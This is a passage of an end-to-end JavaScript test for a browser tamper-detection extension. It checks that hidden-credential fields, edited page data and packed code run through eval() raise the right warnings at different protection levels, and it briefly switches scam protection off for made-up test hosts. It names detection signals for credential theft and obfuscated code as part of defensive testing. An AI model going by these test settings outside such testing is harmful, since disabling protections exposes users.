         { list: w && await signalsOf(w).catch(() => null) });
      if (w) await click(w, "btnIgnore");
    } else if (trick) {
      ok(`5.1.3: ${path} — hidden as a trick: watched closely, its edited data warns, listing tgHiddenCredential`,
         !!w && (await signalsOf(w)).includes(ruleLabel(T.HIDDEN_CREDENTIAL)) && (await signalsOf(w)).includes(ruleLabel(T.DATA_EDITED)),
         { list: w && await signalsOf(w).catch(() => null) });
      if (w) await click(w, "btnIgnore");
    } else {
      ok(`5.1.3: ${path} — not a trick: not watched closely, no window`, !w, { list: w && await signalsOf(w).catch(() => null) });
    }
    await pg.close();
  }

  // ── level 4: an ordinary page is NOT watched (owner 2026-11-24: only the four ticks) ──
  // 5.1.3: from here on no case needs Scam protection, and at level 4 its suspicious-site warning takes over the
  // made-up test hosts' navigation — so the whole Scam protection is off (its warning has no switch of its own).
  await send({ type: M.MSG_SET_PROTECTION, key: P.PROTECTION_KEY.ENABLE_SCAM_PROTECTION, enabled: false });
  await send({ type: M.MSG_SET_PROTECTION, key: P.PROTECTION_KEY.WARN_SUSPICIOUS_LINKS, enabled: false });   // next version: its own switch
  await send({ type: M.MSG_SET_STARTUP_LEVEL, level: C.LEVEL.HIGH });
  await sleep(APPLY_SETTLE_MS);
  pg = await open(HOST_B, "/article");
  await sleep(ARM_SETTLE_MS);
  warnP = nextWarning(NO_WINDOW_WAIT_MS);
  await pg.evaluate(() => window.doParse());
  w = await warnP;
  ok("owner 2026-11-24: level 4 no longer watches every page — an ordinary page's edited data: no window", !w,
     { list: w && await signalsOf(w).catch(() => null) });
  if (w) await click(w, "btnIgnore");
  await pg.close();

  // ── 5.1.3, level 4: obfuscated code stopped by blockObfuscatedEval is a signal (Suspicious warns at level 4) ──
  pg = await open(HOST_B, "/checkout/packed");
  await sleep(ARM_SETTLE_MS);
  warnP = nextWarning();
  await pg.evaluate(() => window.runPacked());
  w = await warnP;
  ok("5.1.3, level 4, watched page: packed code through eval() is stopped and reported (tgObfuscatedCode)",
     !!w && (await signalsOf(w)).includes(ruleLabel(T.OBFUSCATED_CODE)) && (await signalsOf(w)).includes("eval") &&
     (await w.textContent("#tgRating")) === ratingLabel(C.TAMPER_RATING.SUSPICIOUS), { list: w && await signalsOf(w).catch(() => null) });
  if (w) await click(w, "btnIgnore");
  await pg.close();
} catch (e) {
  failed++;
  console.error("e2e-tamper-guard: error —", e);
} finally {
  if (ctx) await ctx.close().catch(() => {});
  server.close();
}

if (failed) { console.error(`e2e-tamper-guard: FAIL — ${failed} case(s)`); process.exit(EXIT.FAILED); }
console.log("e2e-tamper-guard: ALL PASS");
process.exit(EXIT.OK);
